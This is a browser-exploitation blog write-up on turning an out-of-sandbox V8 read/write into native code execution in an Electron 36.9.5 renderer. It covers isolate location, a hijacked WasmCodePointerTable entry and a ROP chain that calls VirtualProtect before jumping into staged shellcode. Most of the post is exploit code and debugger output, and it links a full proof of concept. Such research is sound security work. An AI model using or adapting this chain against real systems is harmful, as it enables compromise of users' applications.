---
layout: post
title: "From V8 Sandbox Escape to Renderer Code Execution"
date: 2026-12-21
categories: [browser-exploitation, v8]
tags: [chrome, v8, v8-sandbox, electron, renderer, exploitation, windows]
image: /v8_blog/blog1_files/preview-v8.png
description: >-
  Starting from an arbitrary read/write outside the V8 sandbox, the last mile to
  native code execution in an Electron 36.9.5 renderer: locating the isolate,
  hijacking the WasmCodePointerTable entry of a WASM function, and driving a ROP
  chain to VirtualProtect and the shellcode.
---

## TL;DR

This post picks up a Chrome/V8 renderer exploit where most writeups stop: a stable arbitrary read/write that already reaches outside the V8 sandbox. From there it covers the last mile to native code execution in the renderer process — locate the V8 isolate from a single leaked pointer, derive the heap and application bases, resolve `VirtualProtect` and a handful of ROP gadgets from the application binary, stage shellcode in a JavaScript array, overwrite the WasmCodePointerTable entry of an exported WebAssembly function to seize its call target, and lay that function’s arguments out as a ROP chain that calls `VirtualProtect` on the shellcode and jumps to it.

It runs against Electron 36.9.5 (x64) but is written as a template: every address is derived at runtime and every offset is shown being recovered in WinDbg, so the same logic transfers to any build whose renderer is already compromised. The initial bug, the in-sandbox primitive and the V8 sandbox escape are out of scope.

## 1. Starting point

This post starts from two issues:

| Stage | Issue |
| --- | --- |
| Hole leak → arbitrary heap read/write | [issues.chromium.org/issues/449760249](https://issues.chromium.org/issues/449760249) | Fixed, CVE-2025-12433 |
| V8 sandbox bypass | [issues.chromium.org/issues/446113730](https://issues.chromium.org/issues/446113730) | Fixed, no CVE listed |

The hole leak is converted into a stable read/write primitive inside the V8 heap, and the sandbox bypass extends it to read/write outside the V8 sandbox. Now what?

Three values carry over from those stages and are used below without further introduction:

- `native_read64(addr)`: the 64-bit read primitive that works outside the sandbox.
- `sig_base`: the address leaked by the sandbox bypass (§2.1).
- `cage_base`: the base of the V8 pointer-compression cage.

`ToHex()` is a small helper that prints a BigInt address in hex.

The demo target throughout is an Electron application rather than `d8`, so the debugger sessions below are attached to `electron.exe` and symbols resolve against the `electron` module.

## 2. Locating the isolate base

### 2.1 The leaked anchor: `sig_base`

The V8 sandbox escape gives us a single leaked address, which we’ll call `sig_base`. It points into the memory region that also holds the V8 isolate. The native read/write primitive, the one that works outside the sandbox, lets us read memory at offsets from it.

`sig_base` alone isn’t enough. Before we can do anything else, we need the actual **isolate base**. A debugger gives us the reference value: `r13` when execution stops at `%SystemBreak()`. On x64, V8 reserves `r13` as its root register (`kRootRegister`), so the register points into the isolate whenever V8-generated code is running. As §2.4 shows, it points `0x80` bytes past the isolate’s start. (`%SystemBreak()` is a V8 runtime intrinsic, so natives syntax must be enabled; in Electron that means launching it with `--js-flags=--allow-natives-syntax`.)

The isolate base matters because it is how V8-generated code reaches per-isolate state. Through `r13`, the code addresses the isolate’s `IsolateData` block at fixed offsets. That block holds the tables the engine relies on at run time, such as the roots table, the external reference table and the builtin entry table.

### 2.2 Attaching WinDbg

First, print the leaked address from the exploit:

```js
console.log("[*] sig_base: 0x" + sig_base.toString(16));
```

Next, attach WinDbg to the running Electron process (`electron.exe`). In the example run used throughout this section:

```
sig_base == 0x165400110880
```

### 2.3 Finding a stored copy of `r13`

The exploit cannot read `r13`, but it can read memory. So the question becomes: where, relative to `sig_base`, does the process keep a copy of the isolate pointer?

The debugger answers that. Add a breakpoint to the script:

```js
%SystemBreak();
```

When WinDbg breaks, read the root register:

```
0:000> r r13
r13=0000165400454080
```

Then search memory upward from `sig_base` for a quadword holding that value:

```
0:000> s -q 0x165400110880 L?0x10000000 0000165400454080
00001654`004598c8  00001654`00454080 00001654`00463870
```

The first hit is at `0x1654004598c8`. Its distance from `sig_base` is:

```
0:000> ? 00001654`004598c8 - 0x165400110880
Evaluate expression: 3444808 = 00000000`00349048
```

So in this run, a copy of the isolate pointer is stored at `sig_base + 0x349048`.

The absolute addresses are specific to this run and don’t matter; only the offset does. Even the offset isn’t stable from run to run, so the exploit can’t simply read from `sig_base + 0x349048`. Repeating the measurement over several runs shows, however, that the stored copy always lands in a narrow window above `sig_base`, small enough to scan.

### 2.4 Scanning for the isolate

The window observed across runs is:

```
sig_base + 0x348000  ..  sig_base + 0x34a000
```

The example hit at `+0x349048` falls inside it.

Two properties identify the isolate pointer among the quadwords in that window:

- **Upper 32 bits:** it shares the upper 32 bits of `cage_base`. The isolate lives in the same 4 GB region as the cage.
- **Low 12 bits:** its low 12 bits are `0x080`. `r13` does not point at the start of the isolate. V8 biases the root register `0x80` bytes into the structure (`kRootRegisterBias`) so that more fields can be reached with short signed displacements. Since the isolate starts on a page boundary, every pointer equal to `r13` ends in `0x080`.

The scan walks the window 8 bytes at a time with the native read primitive. It stops at the first quadword that matches both properties and subtracts the `0x80` bias, which gives `iso_addr`, the start of the isolate:

```js
let iso_addr = 0n;
for (let addr = sig_base + 0x348000n; addr < sig_base + 0x34a000n; addr += 8n) {
  let v;
  try { v = native_read64(addr); } catch (e) { continue; }
  if ((v >> 32n) === (cage_base >> 32n) && (v & 0xfffn) === 0x080n) {
    iso_addr = v - 0x80n;
    console.log('[+] iso_addr: ' + ToHex(iso_addr));
    break;
  }
}
```

From here on, offsets appear in two frames. Layout facts come from WinDbg and are given relative to `r13`, the actual layout in memory. Offsets in the JavaScript are relative to `iso_addr` as `native_read64` takes them, and sit `0x08` off that raw layout.

### 2.5 Verifying the result

A matching bit pattern alone could be a false positive, so the candidate is checked against a property of the isolate: it holds a self-reference. Reading `iso_addr` with the native read primitive must therefore return `iso_addr` itself; if it doesn’t, the exploit stops instead of continuing with a bad pointer:

```js
let v2 = native_read64(iso_addr);
console.log(ToHex(v2));
if (v2 !== iso_addr) {
  console.log('[-] iso_addr verification failed');
  throw new Error('iso_addr verification failed');
} else {
  console.log('[+] iso_addr verification correct: ' + ToHex(iso_addr));
}
```

## 3. Heap base and application base

With `iso_addr` verified, two more addresses follow from fixed positions in the isolate: the heap base is read directly, and the application base is computed from a built-in pointer.

### 3.1 Heap base

In the WinDbg layout, the heap base is the isolate’s first entry, at `r13 - 0x80`. In the exploit it is read relative to `iso_addr`:

```js
let heap_base = native_read64(iso_addr - 0x08n);
```

### 3.2 Application base

The slots starting at the root register (`r13`) hold pointers to built-ins embedded in the application binary. Dumping the first two:

```
0:000> dq r13 L2
00001654`00454080  00007ff6`8fd90740 00007ff6`8fd90800
```

Disassembling the second pointer shows it is `Builtins_DummyBuiltin`:

```
0:000> u 00007ff6`8fd90800 L2
electron!Builtins_DummyBuiltin:
00007ff6`8fd90800 498b9d582f0000  mov     rbx,qword ptr [r13+2F58h]
00007ff6`8fd90807 e974020000      jmp     electron!Builtins_AdaptorWithBuiltinExitFrame0 (00007ff6`8fd90a80)
```

This layout is fixed in isolate memory, so the slot at `r13 + 0x08` always points to `Builtins_DummyBuiltin`. That makes it a reliable anchor into the image: subtracting the function’s RVA from the pointer gives the module base. In WinDbg, a module name used in an expression evaluates to the module’s load address, so the RVA is:

```
0:000> ? 00007ff6`8fd90800 - electron
Evaluate expression: 70977536 = 00000000`043b0800
```

### 3.3 In JavaScript

Both bases are read relative to `iso_addr`:

```js
let heap_base = native_read64(iso_addr - 0x08n);
const app_base = native_read64(iso_addr + 0x80n) - 0x43B0800n; // electron!Builtins_DummyBuiltin
```

The RVA `0x43B0800` belongs to this particular binary. For another build, measure it again with the same `u` / `?` steps.

## 4. Resolving VirtualProtect

With the application base known, any function the Electron binary imports can be located from its address inside the image. The one the exploit needs next is `VirtualProtect`, reached through `KERNEL32!VirtualProtectStub`.

The Electron image stores the resolved address of `VirtualProtect` in its import table. Searching the module's address range for a stored pointer to `VirtualProtectStub` locates that slot:

```
0:012> s -q Electron L?0x10000000 KERNEL32!VirtualProtectStub
00007ff6`97458910  00007fff`60d78460 00007fff`60d82250
```

The slot is at `0x7ff697458910` and holds `0x7fff60d78460`. Confirm the stored value:

```
0:012> dq 00007ff6`97458910 L1
00007ff6`97458910  00007fff`60d78460
```

Disassembling the target confirms it is the KERNEL32 stub, itself a jump through KERNEL32's own import slot for the real implementation in `kernelbase`:

```
0:012> u 00007fff`60d78460 L1
KERNEL32!VirtualProtectStub:
00007fff`60d78460 48ff25e9320500  jmp     qword ptr [KERNEL32!_imp_VirtualProtect (00007fff`60dcb750)]
```

So the slot found inside Electron is its import entry for `VirtualProtect`, and reading it yields a callable address for the API. Its RVA within the image is:

```
0:012> ? 00007ff6`97458910 - electron
Evaluate expression: 195528976 = 00000000`0ba78910
```

In JavaScript, that gives the address of the import slot from `app_base`:

```javascript
const vp_iat = app_base + 0xBA78910n; // Electron IAT slot for KERNEL32!VirtualProtect
```

As with the DummyBuiltin RVA, `0xBA78910` is specific to this binary and must be re-measured for another build.

## 5. Getting execution

The previous sections produced everything the final step needs: a read/write primitive that reaches outside the sandbox, the application base, and the address of Electron’s import slot for `VirtualProtect`. Two things are still missing:

- **Executable memory.** The shellcode is staged in the backing store of a JavaScript array. That memory is mapped read/write, so `VirtualProtect` is used to add execute permission to it.
- **A control transfer.** Making the page executable runs nothing by itself. The call target of an exported WebAssembly function is overwritten, so calling that function from JavaScript sends execution to the chosen address.

### 5.1 Declaring the WASM call gate

The function is declared with fourteen `i64` parameters and an empty body, then exported:

```js
let vp_builder = new WasmModuleBuilder();
vp_builder.addFunction('vp_trigger', makeSig([
    kWasmI64, kWasmI64, kWasmI64, kWasmI64, kWasmI64,
    kWasmI64, kWasmI64, kWasmI64, kWasmI64,
    kWasmI64, kWasmI64, kWasmI64, kWasmI64,
    kWasmI64,
], []))
    .addBody([]).exportFunc();
let vp_trigger = vp_builder.instantiate().exports.vp_trigger;
```

The body is empty because the function is never meant to run its own code. The parameters carry values used later in the chain; they are typed `i64` so each holds a full 64-bit value.

### 5.2 How the call target is resolved

Calling `vp_trigger(...)` does not jump straight to a raw code address. Under the [V8 sandbox](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/sandbox/README.md), raw pointers on the V8 heap are replaced by indices into tables that live outside the sandbox. For code objects that table is the [code pointer table](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/sandbox/code-pointer-table.h): each entry stores the `Code` object together with the raw entrypoint of its instruction stream. Code running inside the sandbox can therefore only reach an entrypoint already in the table, a coarse-grained form of forward-edge [control-flow integrity](https://v8.dev/blog/control-flow-integrity).

WebAssembly has its own table of the same kind, the **WasmCodePointerTable** (`src/wasm/wasm-code-pointer-table.h`). A WASM call stores an index rather than a raw pointer, and the call site resolves the entrypoint from the table. `vp_trigger` therefore lands at whatever entrypoint its table entry holds.

Two properties of this design are what the exploit builds on:

- **The table is reachable from the isolate.** A pointer to it sits at a fixed offset from the isolate, so the out-of-sandbox primitive can find it without another leak.
- **The entry can be rewritten from outside the sandbox.** The indirection protects the entry against an attacker confined to the sandbox. The primitive here writes from outside it, so the entry can be pointed wherever we choose.

The offset of that table inside the isolate is not a constant the exploit can hardcode; it shifts between V8 versions. It does not have to be guessed, though, because V8’s own code carries it. `Builtins_JSToWasmWrapperAsm` is the builtin that runs when JavaScript calls an exported WebAssembly function: it builds the call frame and loads the WasmCodePointerTable base from the isolate through the root register. Reading that load out of the builtin recovers the offset for whatever build is running.

Resolve the builtin’s address:

```
0:000> x electron!Builtins_JSToWasmWrapperAsm
00007ff6`8fe3be80 electron!Builtins_JSToWasmWrapperAsm (Builtins_JSToWasmWrapperAsm)
```

Disassemble it:

```
0:000> u 00007ff6`8fe3be80 L30
electron!Builtins_JSToWasmWrapperAsm:
00007ff6`8fe3be80 55              push    rbp
00007ff6`8fe3be81 4889e5          mov     rbp,rsp
00007ff6`8fe3be84 6a0e            push    0Eh
00007ff6`8fe3be86 4883ec20        sub     rsp,20h
00007ff6`8fe3be8a 488b7518        mov     rsi,qword ptr [rbp+18h]
00007ff6`8fe3be8e 48897df0        mov     qword ptr [rbp-10h],rdi
00007ff6`8fe3be92 488b4710        mov     rax,qword ptr [rdi+10h]
00007ff6`8fe3be96 48c1e003        shl     rax,3
00007ff6`8fe3be9a 482be0          sub     rsp,rax
00007ff6`8fe3be9d 48896710        mov     qword ptr [rdi+10h],rsp
00007ff6`8fe3bea1 4c8b5f20        mov     r11,qword ptr [rdi+20h]
00007ff6`8fe3bea5 488b5f28        mov     rbx,qword ptr [rdi+28h]
00007ff6`8fe3bea9 8b7f18          mov     edi,dword ptr [rdi+18h]
00007ff6`8fe3beac 498d4b58        lea     rcx,[r11+58h]
00007ff6`8fe3beb0 483bcb          cmp     rcx,rbx
00007ff6`8fe3beb3 0f8d08000000    jge     electron!Builtins_JSToWasmWrapperAsm+0x41 (00007ff6`8fe3bec1)
00007ff6`8fe3beb9 4883eb08        sub     rbx,8
00007ff6`8fe3bebd ff33            push    qword ptr [rbx]
00007ff6`8fe3bebf ebef            jmp     electron!Builtins_JSToWasmWrapperAsm+0x30 (00007ff6`8fe3beb0)
00007ff6`8fe3bec1 498b03          mov     rax,qword ptr [r11]
00007ff6`8fe3bec4 498b5308        mov     rdx,qword ptr [r11+8]
00007ff6`8fe3bec8 498b4b10        mov     rcx,qword ptr [r11+10h]
00007ff6`8fe3becc 498b5b18        mov     rbx,qword ptr [r11+18h]
00007ff6`8fe3bed0 4d8b4b20        mov     r9,qword ptr [r11+20h]
00007ff6`8fe3bed4 f2410f104b28    movsd   xmm1,mmword ptr [r11+28h]
00007ff6`8fe3beda f2410f105330    movsd   xmm2,mmword ptr [r11+30h]
00007ff6`8fe3bee0 f2410f105b38    movsd   xmm3,mmword ptr [r11+38h]
00007ff6`8fe3bee6 f2410f106340    movsd   xmm4,mmword ptr [r11+40h]
00007ff6`8fe3beec f2410f106b48    movsd   xmm5,mmword ptr [r11+48h]
00007ff6`8fe3bef2 f2410f107350    movsd   xmm6,mmword ptr [r11+50h]
00007ff6`8fe3bef8 4d8ba588010000  mov     r12,qword ptr [r13+188h]
00007ff6`8fe3beff 41c7042401000000 mov     dword ptr [r12],1
00007ff6`8fe3bf07 4d8b95182a0000  mov     r10,qword ptr [r13+2A18h]
```

The load that matters is the first `mov r10, qword ptr [r13+disp]` (distinct from the `r12` load just above it):

```
mov     r10, qword ptr [r13+2A18h]
```

Its displacement, `0x2a18` is the offset of the WasmCodePointerTable base from `r13`. In this dump the instruction happens to sit at offset `0x87` from the start of the builtin, but that position is not stable across versions and is not what the technique keys on. What is stable is the load itself: the first `mov r10, [r13+disp]` in the wrapper reads the table base, so its displacement gives the correct offset for the V8 version in front of you.

With the offset known, the last thing to confirm is that this slot really governs where `vp_trigger`’s call lands. The test is to write a recognizable marker into it and invoke the gate.

The load sits at `r13 + 0x2a18`. The JavaScript addresses everything from `iso_addr`, and its offsets sit `0x08` off the raw layout (§2.4). In §3.1 the isolate’s first entry, at `r13 - 0x80`, was reached with `iso_addr - 0x08`; the table slot at `r13 + 0x2a18` is `0x2a98` bytes above that first entry (`0x2a18 + 0x80`), so from the same anchor it is `iso_addr - 0x08 + 0x2a98`:

```js
native_write64(iso_addr - 0x08n + 0x2a98n, 0x41414141n);

vp_trigger(/* args */); // crash at 0x41414141
```

Calling `vp_trigger` with any arguments now faults, with the instruction pointer sitting at `0x41414141`: the value written into the slot is what the gate ends up calling. The slot controls the destination of the call. §5.3 replaces the marker with a real one.

### 5.3 Calling VirtualProtect with a ROP chain

The slot now points `vp_trigger`’s call wherever we choose, but the shellcode still can’t be run directly. Its backing store is mapped read/write, not executable, so jumping straight into it faults under W^X. The page has to be made executable first — a call to `VirtualProtect` on the shellcode’s address — and only then can control transfer to it.

A single overwritten call target can’t express that on its own: it has to call `VirtualProtect` with the right arguments and *then* jump to the result. Chaining those two actions is the job of a small ROP chain. Calling the redirected `vp_trigger` drives the chain, which stages `VirtualProtect`’s arguments, calls it to add execute permission to the page, and transfers control to the shellcode.

The chain is assembled entirely from code already in the Electron image: short instruction sequences ending in `ret` (or in a `jmp`), located by their opcode bytes. Each gadget is found the same way — scan the module for the bytes of the sequence, take the first hit, and convert its address into an RVA against the module base.

Take `pop rcx; ret`, the gadget that loads the first integer argument under the x64 calling convention. Its bytes are `59 c3`. Scan the image for them and read the first match:

```
0:000> s -b electron L?0x1000000 59 c3
00007ff6`8ba951b2  59 c3 90 90 90 90 90 90-90 90 90 90 90 90 4d 63  Y.............Mc
00007ff6`8ba9756d  59 c3 90 41 51 50 48 83-ec 20 f3 0f 7f 34 24 f3  Y..AQPH.. ...4$.
00007ff6`8ba97753  59 c3 90 90 90 90 90 90-90 90 90 90 90 f3 0f 6f  Y..............o
*** trimmed: the scan returns many hits; only the first is needed ***

0:000> ? 00007ff6`8ba951b2 - electron
Evaluate expression: 741810 = 00000000`000b51b2
```

The first hit is at `0x7ff68ba951b2`, an RVA of `0xb51b2`. Added to `app_base`, that is the gadget’s runtime address. Repeating the scan for each sequence gives the set the chain needs:

```js
const pop_rcx_ret = app_base + 0xB51B2n;  // 59 c3       pop rcx; ret
const pop_rdx_ret = app_base + 0xB877En;  // 5a c3       pop rdx; ret
const pop_r8_ret  = app_base + 0x3B81C1n; // 41 58 c3    pop r8; ret
const jmp_mem_rax = app_base + 0xCB0F2n;  // ff 20       jmp qword ptr [rax]
const jmp_rbx     = app_base + 0xDC6B2n;  // ff e3       jmp rbx
```

The offsets belong to this binary; on another build each gadget is re-located with the same scan.

### 5.4 Writing the shellcode

For the demonstration the shellcode is trivial: an `int3` (`0xcc`) trap followed by `nop`s. It only breaks into the debugger, which is enough to prove control transfer; a real payload is written the same way by changing the byte array.

Start with a buffer to hold it:

```js
const ARR_SIZE = 0x10000;
const fakeAB = new ArrayBuffer(Number(ARR_SIZE));
const fakeView = new DataView(fakeAB);
```

With the V8 sandbox enabled, the `ArrayBuffer` does not store a raw pointer to its backing store; it stores a handle that references it from outside sandboxed reach. The handle sits at offset `0x28` in the object and is read as a 32-bit value:

```js
const ab_addr = addrOf(fakeAB);
console.log('[+] ab_addr: ' + ToHex(ab_addr));
const raw_handle = heap_read64(ab_addr + 0x28n) & 0xffffffffn;
console.log('[+] raw_handle: ' + ToHex(raw_handle));
```

The handle is the backing store’s offset from the heap base, stored shifted right by 8. Shifting it back and adding `heap_base` (from §3.1) gives the real address:

```js
const backing_store = heap_base + (raw_handle << 8n);
```

Two things go into the buffer: the shellcode and a copy of `app_base`. Storing `app_base` in the buffer lets the shellcode read the module base from a known offset instead of recomputing it:

```js
// shellcode at offset 0x300, app_base at offset 0x250
const SHELLCODE_OFFSET = 0x300n;
const APP_BASE_OFFSET = 0x250n;

fakeView.setBigUint64(Number(APP_BASE_OFFSET), app_base, true);
```

Then write the shellcode bytes at offset `0x300`:

```js
const shellcode = ['0xcc', '0x90', '0x90', '0x90', '0x90', '0x90'];

for (let i = 0; i < shellcode.length; i++) {
    fakeView.setUint8(Number(SHELLCODE_OFFSET) + i, shellcode[i]);
}
```

The shellcode’s runtime address is `backing_store + SHELLCODE_OFFSET`. The three addresses the chain will need are now known:

```js
const shellcode_addr = backing_store + SHELLCODE_OFFSET;

console.log('[+] app_base: ' + ToHex(app_base));
console.log('[+] vp_iat: ' + ToHex(vp_iat));
console.log('[+] shellcode_addr: ' + ToHex(shellcode_addr));
```

From one run:

```
[+] iso_addr verification correct: 0x384c00454000
[+] heap_base: 0x22800000000
[+] backing_store: 0x22c00008000
[+] app_base: 0x7ff68b9e0000
[+] vp_iat: 0x7ff697458910
[+] shellcode_addr: 0x22c00008300
```

WinDbg confirms the shellcode at `backing_store + 0x300`:

```
u 0x22c00008300
0000022c`00008300 cc              int     3
0000022c`00008301 90              nop
0000022c`00008302 90              nop
0000022c`00008303 90              nop
0000022c`00008304 90              nop
0000022c`00008305 90              nop
```

and `app_base` at `backing_store + 0x250`:

```
dq 0x22c00008250 L1
0000022c`00008250  00007ff6`8b9e0000
```

### 5.5 Assembling and firing the chain

The chain is driven through the gate: the WASM entry point is aimed at the buffer, and the buffer’s first qword is the first gadget. Place that gadget address at offset 0:

```js
fakeView.setBigUint64(0x00, pop_rcx_ret, true);
```

Then overwrite the same table slot used for the dummy write in §5.2 — `iso_addr - 0x08 + 0x2a98`, i.e. `r13 + 0x2a18` — this time with the buffer’s address instead of a marker:

```js
native_write64(iso_addr - 0x08n + 0x2a98n, backing_store - 0x60n);
```

Calling `vp_trigger` now transfers to `pop_rcx_ret`: its `pop rcx` discards the wasm return address and its `ret` continues down the chain.

The `- 0x60` compensates for an offset V8 adds during the lookup. The entry isn’t called straight from `[r13 + 0x2a18]`; after loading the table base into `r10` (the `mov r10, qword ptr [r13+2A18h]` from §5.2) V8 adds a fixed amount before fetching the code pointer. On this build that amount is `0x60`, so writing `backing_store - 0x60` makes the fetch land on the buffer’s first qword.

A breakpoint on that instruction shows it. Set it, then trigger `vp_trigger`:

```
Breakpoint 0 hit
electron!Builtins_JSToWasmWrapperAsm+0x87:
00007ff6`8fe3bf07 4d8b95182a0000  mov     r10,qword ptr [r13+2A18h] ds:00000f2c`00456a98=0000039800007fa0
0:000> dq 0000039800007fa0
00000398`00007fa0  ????????`???????? ????????`????????
00000398`00007fb0  ????????`???????? ????????`????????
00000398`00007fc0  ????????`???????? ????????`????????
00000398`00007fd0  ????????`???????? ????????`????????
00000398`00007fe0  ????????`???????? ????????`????????
00000398`00007ff0  ????????`???????? ????????`????????
00000398`00008000  00007ff6`8ba951b2 00000000`00000000
00000398`00008010  00000000`00000000 00000000`00000000
0:000> dq 0000039800007fa0+0x60 L1
00000398`00008000  00007ff6`8ba951b2
```

The slot holds `backing_store - 0x60` (`...7fa0`); `backing_store` itself (that value `+ 0x60`, at `...8000`) holds `pop_rcx_ret` (`0x7ff68ba951b2`), the first gadget. These absolute addresses are from a separate run, so they differ from §5.4’s.

`0x60` is not fixed across builds — it appears to track the buffer length or a similar factor — but it is constant for a given build once found, and this breakpoint is how it is recovered.

Running a chain out of the buffer would mean moving the stack pointer into it first — a `mov rsp, ...` pivot gadget, which is hard to find. The JS-to-WASM wrapper removes the need for one. As its disassembly in §5.2 shows, it loads the leading arguments into registers and pushes the rest onto the stack before entering the function, so the exact stack the chain needs is produced just by choosing `vp_trigger`’s arguments.

`VirtualProtect` writes the previous protection value through a pointer, so a writable scratch location is reserved for it:

```js
const scratch_addr = backing_store + 0x200n;
```

Then the call is made with its arguments laid out as the chain:

```js
function asd() {
    vp_trigger(
        vp_iat,          // arg1 → rax
        0x41414141n,              // arg2
        0x42424242n,              // arg3
        shellcode_addr,  // arg4 → rbx
        scratch_addr,    // arg5 → r9 (lpflOldProtect, preserved through chain)
        pop_rcx_ret,     // arg6 → pop_rcx_ret again (2nd run; pops arg7 into rcx)
        shellcode_addr,  // arg7 → rcx
        pop_rdx_ret,     // arg8
        0x1000n,         // arg9 → rdx
        pop_r8_ret,      // arg10
        0x40n,           // arg11 → r8
        jmp_mem_rax,     // arg12 → VirtualProtect (r9 already set)
        jmp_rbx,         // arg13 → shellcode
        0x43434343n,
        0x44444444n,
        0x45454545n
    );
};
```

The first five arguments land in registers: `rax = vp_iat`, `rbx = shellcode_addr`, `r9 = scratch_addr`. `rax` and `rbx` are consumed at the end of the chain; `r9` is `VirtualProtect`’s fourth argument, `lpflOldProtect`, and nothing in the chain touches it. The arguments from the sixth on are pushed to the stack as the classic interleaved ROP layout — a gadget, then the value it pops, then the next gadget:

- `pop rcx; ret` → `rcx = shellcode_addr` (`lpAddress`)
- `pop rdx; ret` → `rdx = 0x1000` (`dwSize`, one page)
- `pop r8; ret` → `r8 = 0x40` (`flNewProtect`, `PAGE_EXECUTE_READWRITE`)
- `jmp qword ptr [rax]` → enters `VirtualProtect` through the IAT slot held in `rax`
- `jmp rbx` → after `VirtualProtect` returns, jumps to `rbx`, the shellcode

The chain is entered by running `pop_rcx_ret` twice. Reached first from the buffer (above), its `pop rcx` discards the wasm return address and its `ret` lands on the first stacked argument — `pop_rcx_ret` again, at arg 6. A breakpoint on that second run shows the stacked chain in place and the load it performs:

```
electron!WelsI16x16LumaPredH_sse2+0x212:
00007ff6`8ba951b2 59              pop     rcx
0:000> dq rsp
00000002`8c1fc7e8  00000398`00008300 00007ff6`8ba9877e
00000002`8c1fc7f8  00000000`00001000 00007ff6`8bd981c1
00000002`8c1fc808  00000000`00000040 00007ff6`8baab0f2
00000002`8c1fc818  00007ff6`8babc6b2 00000000`43434343
*** trimmed: lower rows are unrelated frame data ***
0:000> t
0:000> r rcx
rcx=0000039800008300
```

WinDbg labels the gadget with a nearby symbol (`WelsI16x16LumaPredH_sse2+0x212`); the address is `pop_rcx_ret`. `rsp` holds the chain exactly as the arguments were laid out — `shellcode_addr`, `pop_rdx_ret`, `0x1000`, `pop_r8_ret`, `0x40`, `jmp_mem_rax`, `jmp_rbx`, `0x43434343` — and stepping the `pop` sets `rcx = shellcode_addr` (`0x39800008300`). Each `ret` then walks to the next gadget, as listed above.

The net call is `VirtualProtect(shellcode_addr, 0x1000, PAGE_EXECUTE_READWRITE, scratch_addr)`: it lifts execute protection on the page, and control then falls through to the shellcode. The remaining literals (`0x41414141`, `0x42424242`, and the trailing values) are filler for register and stack slots the chain overwrites or never reads.

Calling `asd()` fires the sequence end to end — the overwritten WASM entry runs the gadget chain, `VirtualProtect` marks the buffer executable, and the chain jumps into it. That is native code execution in the renderer.

## 6. Running the demo

The full proof of concept for Electron 36.9.5 (x64) is four files, kept in one folder:

- [`main1.js`](/v8_blog/blog1_files/main1.js) — the Electron main process; it opens a `BrowserWindow` and loads the PoC page.
- [`v8_blog.html`](/v8_blog/blog1_files/v8_blog.html) — the page, with the `RUN_SHELLCODE` button wired to `asd()`.
- [`v8_blog.js`](/v8_blog/blog1_files/v8_blog.js) — the exploit script. It builds the out-of-sandbox read/write primitive (the stages this post treats as given) and then runs the chain described here.
- [`wasm-module-builder.js`](/v8_blog/blog1_files/wasm-module-builder.js) — V8’s own test helper, used to assemble the WebAssembly modules (`makeSig`, `WasmModuleBuilder`, the `kWasm*` constants).

**Get the matching Electron build.** The offsets are specific to Electron 36.9.5 x64, so use that exact release:

- [electron-v36.9.5-win32-x64.zip](https://github.com/electron/electron/releases/download/v36.9.5/electron-v36.9.5-win32-x64.zip) — the runtime (`electron.exe`).
- [electron-v36.9.5-win32-x64-symbols.zip](https://github.com/electron/electron/releases/download/v36.9.5/electron-v36.9.5-win32-x64-symbols.zip) and [electron-v36.9.5-win32-x64-pdb.zip](https://github.com/electron/electron/releases/download/v36.9.5/electron-v36.9.5-win32-x64-pdb.zip) — the symbols and PDBs, so WinDbg can resolve the `electron!...` names used throughout.

(All three are on the [v36.9.5 release page](https://github.com/electron/electron/releases/tag/v36.9.5).)

**Run it.** From the folder holding the files:

```
electron.exe path\to\main1.js
```

Electron opens a renderer that loads the page and runs `v8_blog.js`. The run is not fully deterministic: the isolate scan (§2.4) can miss, and the page may come up blank or stop partway. If that happens, kill the process (Ctrl+C in the console) and run it again.

A full run logs each stage and ends with the resolved addresses:

![Full run in the renderer console, through to shellcode_addr](/v8_blog/blog1_files/renderer-full-run.png)

**Break on the shellcode.** With a full run on screen, attach WinDbg to the renderer process (not the main process), then click `RUN_SHELLCODE`. The button calls `asd()`, which fires the chain from §5.5: `VirtualProtect` makes the buffer executable and control jumps into it. The shellcode’s first byte is `0xcc` (`int3`), so WinDbg breaks on it — the first instruction of the shellcode, executing in the renderer.

![WinDbg stopped at the shellcode's int3 (0xcc)](/v8_blog/blog1_files/windbg-int3.png)

## 7. Scope and portability

The reliability of the memory corruption itself is out of scope here — how dependable the initial bug and the in-sandbox primitive are is a separate question. What this post examines is the step that follows: turning an out-of-sandbox read/write into native code execution.

The walkthrough was done on Electron 36.9.5 (x64), and the concrete addresses, offsets and gadget bytes throughout are specific to that build. None of them is hardcoded as a magic constant, the RVAs are per-build stable. Every value is recovered at runtime from a fixed anchor — the isolate from the leaked pointer, the heap and application bases from the isolate, `VirtualProtect` and the gadgets from the application image, the WasmCodePointerTable offset from a builtin, and the table’s `- 0x60` adjustment from a breakpoint — and each of those steps is shown in full.

That makes the chain a template rather than a one-off. Against any other build whose renderer is compromised to the same out-of-sandbox read/write, the same procedure recomputes the same set of values; the logic carries over unchanged and only the measured offsets differ.

## 8. Conclusion

Starting from an arbitrary read/write that already reached outside the V8 sandbox, the chain got to native code execution in the renderer no hardcoded absolute addresses. Every piece was derived at runtime from one anchor: a leaked pointer gave the isolate, the isolate gave the heap and application bases, the application image gave `VirtualProtect` and the ROP gadgets, a builtin gave the WasmCodePointerTable offset, and a breakpoint gave the one adjustment that can’t be read statically.

The step that carried it was the WasmCodePointerTable. The table exists to stop an in-sandbox attacker from forging a code entrypoint, but it assumes the attacker is confined to the sandbox; an out-of-sandbox write reaches the entry directly and turns an exported WebAssembly function into a call to any address. From there the JS-to-WASM wrapper did the awkward part for free — its handling of arguments laid the ROP chain onto the stack, so no stack-pivot gadget was needed to call `VirtualProtect` and jump to the shellcode.

Native code execution in the renderer is where this chain ends and where the next one begins. The renderer is still an OS-sandboxed process, so this is not a full compromise on its own — but on Electron, that foothold is the entire starting point for going after the application itself. A companion post, [Bypassing Electron contextIsolation from a compromised renderer](https://p3rr0x.github.io/browser-exploitation/electron/2026/12/21/electron-contextisolation-bypass.html), picks up from exactly here:, picks up from exactly here: with native code execution in the renderer, it patches Electron’s internal sandbox bundle in memory to run arbitrary JavaScript in the isolated (preload) world, which defeats `contextIsolation` and exposes Electron’s internal bindings — and with them, arbitrary IPC to the main process. Splitting the two keeps each chain followable, rather than folding a browser-exploitation writeup and an Electron-internals one into one unwieldy post.

## References

- [Chromium issue 449760249 — hole leak → arbitrary heap read/write](https://issues.chromium.org/issues/449760249)
- [Chromium issue 446113730 — V8 sandbox bypass](https://issues.chromium.org/issues/446113730)
- [V8 sandbox design (src/sandbox/README.md)](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/sandbox/README.md)
